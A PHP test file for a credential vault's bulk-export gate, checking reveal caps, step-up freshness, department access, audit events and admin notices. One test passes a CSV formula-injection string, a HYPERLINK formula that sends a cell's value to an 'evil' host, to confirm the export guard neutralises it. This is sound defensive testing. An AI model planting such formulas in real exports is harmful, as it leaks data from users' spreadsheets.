<?php
declare(strict_types=1);
require_once __DIR__ . '/support/test_bootstrap.php';   // RR4-9: the common test bootstrap (never reach the live Redis)
/* IR2/IR7/IR29: bulk credential export is gated once; a refusal is all-or-nothing (scratch DB: audit_events). */
require __DIR__ . '/dsF_lib.php';
$root = dirname(__DIR__);
require_once $root . '/includes/vault_reveal.php';
require_once $root . '/includes/vault_page_gate.php';
require_once $root . '/includes/vault_reveal_guard.php';
require_once $root . '/src/Reports/ReportExport.php';
$db = dsF_db();
$db->query('DELETE FROM audit_events');
$actor = ['id' => 7, 'name' => 'Pat', 'is_admin' => true, 'has_password' => true];
$creds = [];
for ($i = 1; $i <= 120; $i++) { $creds[] = ['id' => $i, 'client_id' => 1]; }
$now = 1_000_000;
$fresh = ['vault_stepup_at' => $now - 60];
$stale = ['vault_stepup_at' => $now - 3600];
$events = [];
$rec = function (string $s, array $m) use (&$events, $db): void { $events[] = [$s, $m]; $db->query("INSERT INTO audit_events SET event_type = 'vault.credential_revealed', actor_user_id = 7"); };

// RR2-1: an export counts EVERY credential against the reveal cap (count + N <= limit), so it can never disclose more than the per-row reveal.
$notified = [];
$notify = function (string $m) use (&$notified): void { $notified[] = $m; };
$r = vaultBulkExportGateCore($db, $fresh, $actor, $creds, 'credential_csv_export', 15, 30, $now, $rec, null, $notify);
dsF_ok($r['allowed'] === false && $r['reason'] === 'rate_limited' && $r['error'] !== '' && $events === [] && $notified === [], '120 credentials against a cap of 30: whole export refused, nothing recorded, no admin notice');
$few = array_slice($creds, 0, 30);
$r = vaultBulkExportGateCore($db, $fresh, $actor, $few, 'credential_csv_export', 15, 30, $now, $rec, null, $notify);
dsF_ok($r['allowed'] === true, 'exactly 30 credentials at 0/30 are allowed');
$reveals = array_filter($events, static fn (array $e): bool => $e[1]['mode'] === 'export');
$summ = array_values(array_filter($events, static fn (array $e): bool => $e[1]['mode'] === 'export_summary'));
dsF_ok(count($reveals) === 30 && count($summ) === 1 && $summ[0][1]['count'] === 30 && count($summ[0][1]['credential_ids']) === 30, 'one audit event per credential plus one summary naming all 30');
dsF_ok(vaultRevealCount($db, 7) === 31, 'the hook inserted one counted row per recorder call (30 credentials + summary)');
$db->query('DELETE FROM audit_events');
for ($i = 0; $i < 25; $i++) { $db->query("INSERT INTO audit_events SET event_type = 'vault.credential_revealed', actor_user_id = 7"); }
$events = []; $notified = [];
$r = vaultBulkExportGateCore($db, $fresh, $actor, array_slice($creds, 0, 6), 'client_pdf_export', 15, 30, $now, $rec, null, $notify);
dsF_ok($r['allowed'] === false && $r['reason'] === 'rate_limited' && $events === [], '25 already used + 6 requested > 30: refused');
$r = vaultBulkExportGateCore($db, $fresh, $actor, array_slice($creds, 0, 5), 'client_pdf_export', 15, 30, $now, $rec, null, $notify);
dsF_ok($r['allowed'] === true && count($notified) === 1 && str_contains($notified[0], 'client_pdf_export'), '25 used + 5 requested = 30: allowed, and the administrators are notified (every bulk export)');
$db->query('DELETE FROM audit_events');
$events = [];

$events = [];
$r = vaultBulkExportGateCore($db, $stale, $actor, $creds, 'credential_csv_export', 15, 30, $now, $rec);
dsF_ok($r['allowed'] === false && $r['reason'] === 'stepup' && $r['error'] !== '' && $events === [], 'lapsed step-up: whole export refused with a message, nothing recorded');

$db->query('DELETE FROM audit_events');
for ($i = 0; $i < 30; $i++) { $db->query("INSERT INTO audit_events SET event_type = 'vault.credential_revealed', actor_user_id = 7"); }
$r = vaultBulkExportGateCore($db, $fresh, $actor, $creds, 'credential_csv_export', 15, 30, $now, $rec);
dsF_ok($r['allowed'] === false && $r['reason'] === 'rate_limited' && $events === [], 'user already at the reveal cap: whole export refused, nothing recorded');

$db->query('DELETE FROM audit_events');
$events = [];
$r = vaultBulkExportGateCore($db, $fresh, $actor, [['id' => 1, 'client_id' => 1], ['id' => 2, 'client_id' => 9]], 'credential_csv_export', 15, 30, $now, $rec, fn (int $c): bool => $c === 1);
dsF_ok($r['allowed'] === false && $r['reason'] === 'access' && $events === [], 'one credential in a department the user cannot reach: whole export refused');

$sso = ['id' => 8, 'name' => 'Sam', 'is_admin' => false, 'has_password' => false];
$r = vaultBulkExportGateCore($db, $stale, $sso, [['id' => 1, 'client_id' => 0]], 'credential_csv_export', 15, 30, $now, $rec, fn (int $c): bool => true, $notify);
dsF_ok($r['allowed'] === true, 'SSO user (no local password) has no step-up to satisfy, same as the per-row guard');

// IR29: formula guard on Name / Description / URI; secrets reversibly guarded
use ITFlow\Reports\ReportExport as RE;
dsF_ok(RE::cell('=HYPERLINK("https://evil/?"&D2,"x")') === "'=HYPERLINK(\"https://evil/?\"&D2,\"x\")", 'a formula name is neutralised');
$src = (string) file_get_contents($root . '/agent/post/credential.php');
$block = substr($src, (int) strpos($src, "export_credentials_csv"), 4000);
dsF_ok(!str_contains($block, "'[withheld]'") && str_contains($block, 'vaultBulkExportGate('), 'handler: gate called, no placeholder rows written');
dsF_ok(str_contains($block, 'ReportExport::cell($row[\'credential_name\'])') && !str_contains($block, 'ReportExport::cell($credential_password)'), 'handler: name guarded, password not through the one-way guard');
$cl = (string) file_get_contents($root . '/agent/post/client.php');
dsF_ok(str_contains($cl, "vaultBulkExportGate(\$mysqli, \$pdf_cred_rows, 'client_pdf_export')") && !str_contains($cl, "= '[withheld]'"), 'department PDF: gate called once, no placeholder');
dsF_ok(str_contains($cl, 'lookupUserPermission("module_credential") >= 3') && !str_contains($cl, 'lookupUserPermission("module_credential") >= 1) {\n        $export_credentials'), 'department PDF: credentials section needs module_credential level 3 (same as the CSV)');
$db->query('DELETE FROM audit_events');
dsF_done();
